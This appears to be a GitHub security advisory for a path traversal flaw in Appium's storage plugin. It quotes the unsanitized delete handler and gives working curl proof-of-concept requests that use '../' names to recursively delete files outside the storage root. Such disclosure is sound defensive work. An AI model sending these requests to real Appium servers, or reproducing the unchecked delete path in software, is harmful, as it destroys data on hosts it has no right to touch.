---
id: "ghsa-jwgx-mp9m-jwcr"
title: "GHSA-jwgx-mp9m-jwcr: appium allows unauthenticated arbitrary file/directory deletion in @appium/storage-plugin"
aliases:
  - "GHSA-jwgx-mp9m-jwcr"
  - "CVE-2026-58192"
order: 79738879
ghsa:
  id: "GHSA-jwgx-mp9m-jwcr"
  severity: "HIGH"
  published: "2026-11-20T14:34:30Z"
  modified: "2026-11-20T14:34:30Z"
  ecosystems:
    - "npm"
  packages:
    - "@appium/storage-plugin"
  cwes:
    - "CWE-22"
    - "CWE-73"
---

# GHSA-jwgx-mp9m-jwcr: appium allows unauthenticated arbitrary file/directory deletion in @appium/storage-plugin

| Field | Value |
| --- | --- |
| Advisory | GHSA-jwgx-mp9m-jwcr |
| Aliases | CVE-2026-58192 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:N/I:H/A:N` |
| Weaknesses | [CWE-22](https://cwe.mitre.org/data/definitions/22.html), [CWE-73](https://cwe.mitre.org/data/definitions/73.html) |
| Published | 2026-11-20T14:34:30Z |
| Modified | 2026-11-20T14:34:30Z |
| Reviewed by GitHub | 2026-11-20T14:34:30Z |
| Published by NVD | 2026-07-08T21:16:52Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | @appium/storage-plugin | introduced 0, fixed 1.1.6 |  |

## Details

#### Summary

The Appium storage plugin exposes an HTTP endpoint `POST /storage/delete` that takes a user-supplied `name` and deletes it from the server storage folder. The handler passes `name` straight into `path.join(storageRoot, name)` and then `fs.rimraf()` **without any path sanitization**. By sending a `name` containing `../` sequences, an unauthenticated remote client can escape the storage root and **recursively delete arbitrary files and directories** that the Appium process user can write, anywhere on the host filesystem.

The same plugin's *upload* path validates the name via `fs.sanitizeName` (`requireValidItemOptions`), but the *delete* path does not an asymmetry that makes the missing validation unambiguous.


##### Details

Published build (`node_modules/@appium/storage-plugin/build/lib/storage.js`), and source (`packages/storage-plugin/lib/`):

- `packages/storage-plugin/lib/storage.ts:65-75` — `Storage.delete()`:
  ```ts
  async delete(name: string): Promise<boolean> {
    if (name.toLowerCase().endsWith(TMP_EXT)) {
      return false;
    }
    const destinationPath = path.join(this._root, name);   // <-- no sanitization
    if (!(await fs.exists(destinationPath))) {
      return false;
    }
    await fs.rimraf(destinationPath);                       // <-- recursive delete
    return true;
  }
  ```
- `packages/storage-plugin/lib/plugin.ts:77-83` — handler passes raw body:
  ```ts
  STORAGE_HANDLERS.deleteStorageItem = async function deleteStorageItem(req) {
    return await executeStorageMethod(
      async (storage) => await storage.delete(parseRequestArgs(req, ['name']).name),
    );
  };
  ```
`parseRequestArgs` (`plugin.ts:94-106`) only checks that the key exists; it does **not** validate the value.
- Contrast — the upload path *does* sanitize: `storage.ts:53-54` `add()` →
`requireValidItemOptions()` (`storage.ts:236-256`) rejects any `name` that differs from `fs.sanitizeName(name)`. `delete()` skips this entirely.

##### PoC

1. Install and start the server with the storage plugin:
   ```sh
   npm install appium@3.5.0
   ./node_modules/.bin/appium plugin install --source=npm @appium/storage-plugin
   ./node_modules/.bin/appium --use-plugins=storage --address 127.0.0.1 --port 4723
   ```
(Default `--address` is `0.0.0.0`; `127.0.0.1` used here for a contained test.)

2. Plant a victim file/dir outside the storage root, then delete via traversal:
   ```sh
   mkdir -p /tmp/pv_dir && echo SECRET > /tmp/pv_dir/important.txt
   echo single > /tmp/pv_file.txt

   curl -s -X POST http://127.0.0.1:4723/storage/delete \
     -H 'Content-Type: application/json' \
     -d '{"name":"../../../../../../../../../../tmp/pv_file.txt"}'
   # -> {"value":true}

   curl -s -X POST http://127.0.0.1:4723/storage/delete \
     -H 'Content-Type: application/json' \
     -d '{"name":"../../../../../../../../../../tmp/pv_dir"}'
   # -> {"value":true}
   ```

image


##### Impact

An unauthenticated attacker who can reach the Appium HTTP port (network by default, or cross-origin via a victim browser due to default CORS + no auth) can recursively delete any file or directory writable by the Appium process user. On CI runners, device farms, and developer machines this enables destruction of source trees, build artifacts, SSH keys, configuration, or the OS user profile data loss and denial of service. Appium frequently runs with broad privileges on shared device-lab hosts, amplifying impact.

## References

- WEB: <https://github.com/appium/appium/security/advisories/GHSA-jwgx-mp9m-jwcr>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-58192>
- WEB: <https://github.com/appium/appium/pull/22362>
- WEB: <https://github.com/appium/appium/commit/5fee01752f2782e96fbe64fd13520b433d4a7535>
- PACKAGE: <https://github.com/appium/appium>
- WEB: <https://github.com/appium/appium/releases/tag/%40appium/storage-plugin%401.1.6>
